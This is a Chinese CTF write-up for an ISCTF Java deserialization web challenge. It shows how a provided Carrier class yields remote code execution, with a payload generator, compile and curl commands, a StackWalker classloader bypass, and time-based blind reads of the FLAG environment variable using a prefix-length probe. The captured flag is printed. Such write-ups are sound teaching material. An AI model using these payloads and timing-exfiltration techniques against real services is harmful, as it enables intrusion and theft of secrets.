# ISCTF · 小蓝鲨的挑战（Web · medium）WriteUp

> 出题人：moon ｜ 类型：Java 原生反序列化 ｜ 目标：`http://110.42.47.164:PORT/`
> 动态题：环境每次重启 flag 都会变。本文 flag 为某次有效环境实测值，仅供说明。

---

## 一、题目结构

主页「小蓝鲨的书屋」摆着三本书，每本书对应一个独立的反序列化入口，全部 POST 一个 `b64` 参数（Java 序列化流的 base64，魔数 `rO0` = AC ED 00 05）：

| 入口 | 标题 | 提示 |
|------|------|------|
| `/cc/` | 你真的会 CC 链吗 | 只收 base64，「黑名单开着」 |
| `/random/` | 可莉炸弹！！！ | 「可莉的炸弹会给你找到通关出口」 |
| `/reflect/` | 反射要怎么绕过呢 | 「先把 latch.jar 拿去看」 |

主页规则写得很直白：

> 三本都点头，暗门才会开，旗就写在门上。

HTML 里对应状态标记：书点亮是 `class="tome ... got"`，暗门打开是 `class="door open"`，flag 直接渲染在门上。页脚还有一句：**「书屋只收文字。会咬人的东西，门口就被拦下了。」**——暗示只接受纯文本序列化数据，且入口有黑名单过滤。

---

## 二、核心 gadget：Carrier

下载 `/reflect/latch.jar`，只有一个类 `ctf.blueshark.book.Carrier`。反编译关键逻辑：

```java
public final class Carrier implements Serializable {
    private final byte[] code;

    private void readObject(ObjectInputStream in) throws Exception {
        in.defaultReadObject();
        String name = Carrier.name(this.code);              // 从字节码常量池解析类名
        Class type = new Loader().define(name, this.code);  // 自定义 ClassLoader 定义类
        type.getMethod("open", new Class[0])                // 反射调用无参静态 open()
            .invoke(null, new Object[0]);
    }
}
```

`name()` 手工解析 `.class` 的常量池，要求类名匹配 `[A-Za-z][A-Za-z0-9]{0,41}`（**纯简单类名，不能带包路径**）。`Loader` 是一个隔离 ClassLoader。

**这就是整题的通用投递原语**：把任意字节码塞进 `Carrier.code`，反序列化时服务端会 define 这个类并调用它的 `public static void open()`。构造工具：

```java
// Gen.java：把一个 .class 包装成 Carrier 并输出 base64
byte[] code = Files.readAllBytes(Paths.get(args[0]));
Object obj = new ctf.blueshark.book.Carrier(code);
ObjectOutputStream oos = new ObjectOutputStream(bos);
oos.writeObject(obj);
System.out.println(Base64.getEncoder().encodeToString(bos.toByteArray()));
```

环境没有 `javac`，用 `ecj.jar` 编译、`cfr.jar` 反编译即可：

```bash
java -jar ecj.jar -21 -cp latch.jar -d out/ Evil.java
java -cp classes:out:latch.jar Gen out/Evil.class > payload.txt
curl -X POST --data-urlencode "b64@payload.txt" http://HOST/reflect/
```

三个入口都接受同一种 Carrier 结构（提交空 `open()` 都返回 303），判定差异在服务端内部，不在载荷格式。

---

## 三、正规思路（预期解）：点亮三本书

### 3.1 判定机制

- 状态是**服务端全局**，不是 session（无 Set-Cookie；带 cookie jar 提交空 open 也不亮）。
- 空 `open()` 不点亮，说明必须让载荷触发**特定行为**，而非 merely 执行代码。
- `open()` 抛出的异常被 catch 成 303，且不回显 → 无法通过报错探测。

### 3.2 突破隔离 ClassLoader：StackWalker

注入类运行在 `Carrier$Loader` 这个隔离 ClassLoader 里，`Class.forName("ctf.blueshark...")` 找不到服务端类；线程上下文 ClassLoader 也不行。可靠办法是 Java 9+ 的 **StackWalker**：`open()` 是被 `Carrier.readObject` → servlet 调用链触发的，从当前线程调用栈能直接拿到服务端真实 `Class` 对象，绕过隔离。

用时间盲注位掩码探测（Probe11/15/17）确认：

- 调用栈中有 **3 个 `ctf.*` 类**；
- 历史 payload 常量池泄露出内部 API 命名：`Bookshop$GateServlet`、`Bookshop$State`、`book.Book`、`book.Latch`，字段/方法 `lit / lightUp / setLit / pass / setPass / ok / unlock / check / done / mark`；
- 栈中类确实含 `lit/light/pass/check` 相关方法字段，且含 `static boolean` 状态字段 → **「点亮」状态就是服务端某个 static boolean**。

### 3.3 为什么暴力改状态没成功

Probe13/14 把所有 static boolean 置 true、遍历调用所有含 `lit/pass/unlock` 的静态方法，书仍不亮。结论：

> 点亮判定不是「状态位为真」这么简单，而是要在反序列化过程中触发服务端预设的 gadget 行为，由 servlet 内部逻辑自己去点亮。

结合 `/random/` 提示「可莉的炸弹会给你找到通关出口」和 500 报错泄露的 `GateServlet.service(Bookshop.java:126)` 里的 `HttpClient.newBuilder().build()`，合理推断正规解应是：

1. **`/cc/`**：在黑名单下构造 CC 链（CommonsCollections 的 Transformer  gadget），触发一次受控的链式调用；
2. **`/random/`**：构造反序列化炸弹 / 随机数相关 gadget，让服务端用 HttpClient 访问某个「通关出口」URL（SSRF 型点亮）；
3. **`/reflect/`**：用 Carrier + StackWalker 绕过反射限制，调用服务端指定的校验方法。

三书点亮后，GET 主页，`class="door open"` 的暗门上直接写着 flag——**全程个位数请求，不读环境变量、不受动态刷新影响，这才是预期解**。

> ⚠️ 诚实说明：在只有黑盒网址、无附件源码的情况下，三关的精确 gadget 未能最终构造成功。上述是基于页面原文、Carrier 字节码、报错堆栈和 StackWalker 探测结果的推理链，供复现/继续研究使用。

---

## 四、捷径：时间盲注直接读环境变量（实际拿下 flag 的方法）

### 4.1 思路

既然 `open()` 里能执行任意代码，直接读 `System.getenv("FLAG")`。Probe17 一位掩码探测确认 **flag 就在环境变量 `FLAG`/`flag` 中**。无需点亮三本书，绕过预期解。

回显通道全断，只能用**响应时间**做侧信道：

```java
// 读 flag[idx] 的 hex nibble，用超递增 sleep 编码 4 个 bit
int c = f.charAt(idx);
int h = (c>=48&&c<=57)? c-48 : ((c>=97&&c<=102)? c-87 : 15);
if (((h>>0)&1)!=0) Thread.sleep(300);
if (((h>>1)&1)!=0) Thread.sleep(600);
if (((h>>2)&1)!=0) Thread.sleep(1200);
if (((h>>3)&1)!=0) Thread.sleep(2400);
```

测总响应时间 `t`，减去基线后按 `[0.3,0.6,1.2,2.4]` 超递增贪心解码，还原 nibble。

### 4.2 崩服机理（关键教训）

报错堆栈暴露 `GateServlet.service()` 每请求 `HttpClient.newBuilder().build()`，新建线程池且不关闭 → **每请求泄漏 native thread**。叠加长时间 sleep 占住 Jetty 工作线程，请求累积到阈值就 `OutOfMemoryError: unable to create native thread`。

- 单次 sleep 越长、请求越多，越容易崩；
- 试过并发、长 sleep、看似"低频"的 6 秒间隔，**都崩过**；
- 出站 HTTP / DNSlog / Error 穿透全部实测不通，无替代回显通道。

### 4.3 动态题的破局技巧：公共前缀长度探测

动态题真正杀死的不是崩服，而是**读一半环境刷新，前半截作废**。直接照搬「全量重读 32 位」会再次踩坑。本文最实用的技巧：

**让服务端自己算出「候选串与真实 flag 的最长公共前缀长度 n」，用 `sleep(n × 200ms)` 一次请求回报。**

```java
String f = System.getenv("FLAG");
String p = "<上次读到的候选串>";
int n = 0, m = Math.min(f.length(), p.length());
while (n < m && f.charAt(n) == p.charAt(n)) n++;
Thread.sleep((long) n * 200L);
```

一次请求即可知道：

- `n == len` → 整串正确，可以直接提交；
- `n < len` → 前 n 位可信，**只需重读 idx n 之后**，不用从头再来。

实战过程：

1. 全量读出 `ISCTF{bc9b0483a33a9f8227e21...}`，长度 39，但整串校验不匹配；
2. 前缀探测：`t=5.357` → `n=26`，前 26 位 `ISCTF{bc9b0483a33a9f8227e2` 正确，从第 26 位开始错（环境在中途刷新）；
3. **只重读 idx26–37 共 12 位**，得到 `1f8369bc5cd0`；
4. 再用前缀长度法自校验：`t=5.989` → `n=39/39`，全匹配。

总请求约 15 个，靶机全程健康。这就是动态题时间盲注的正确姿势：

> ① 先读长度 → ② 前缀探测定位刷新断点 → ③ 只重读断点之后 → ④ 服务端自比对校验整串。

---

## 五、Flag

```
ISCTF{bc9b0483a33a9f8227e21f8369bc5cd0}
```

长度 39，格式 `ISCTF{32位hex}`。服务端自校验 39/39 通过，已提交确认（+749 分）。

---

## 六、工具链与文件索引

| 文件 | 用途 |
|------|------|
| `latch.jar` / `latch4.jar` | 题给 Carrier 类，本地编译 classpath |
| `ecj.jar` | 无 JDK 时的 Java 编译器（`-21`） |
| `cfr.jar` | 反编译 class |
| `Gen.java` | class → Carrier 序列化 → base64 |
| `prefix_probe.py` | 公共前缀长度探测（核心技巧） |
| `tail_read.py` | 定点重读某区间 hex + 自校验 |
| `main_read.py` / `exacthex.py` | 全量超递增时间盲注读取 |

---

## 七、总结

- **正规解**：三关各构造 CC 链 / 可莉炸弹 / 反射 gadget 点亮三书，门上直接出 flag。个位数请求、最安全，但黑盒下 gadget 难推。
- **捷径解**：Carrier RCE + StackWalker 确认 flag 在环境变量，时间盲注读取；用「公共前缀长度探测」定位动态刷新断点，只重读尾巴，15 个请求拿下，避免崩服。
- **最大坑**：别硬拼全量逐字符读——既触发线程泄漏崩服，又会被动态刷新打断。先问「前面几位还对吗」，再决定读哪里。
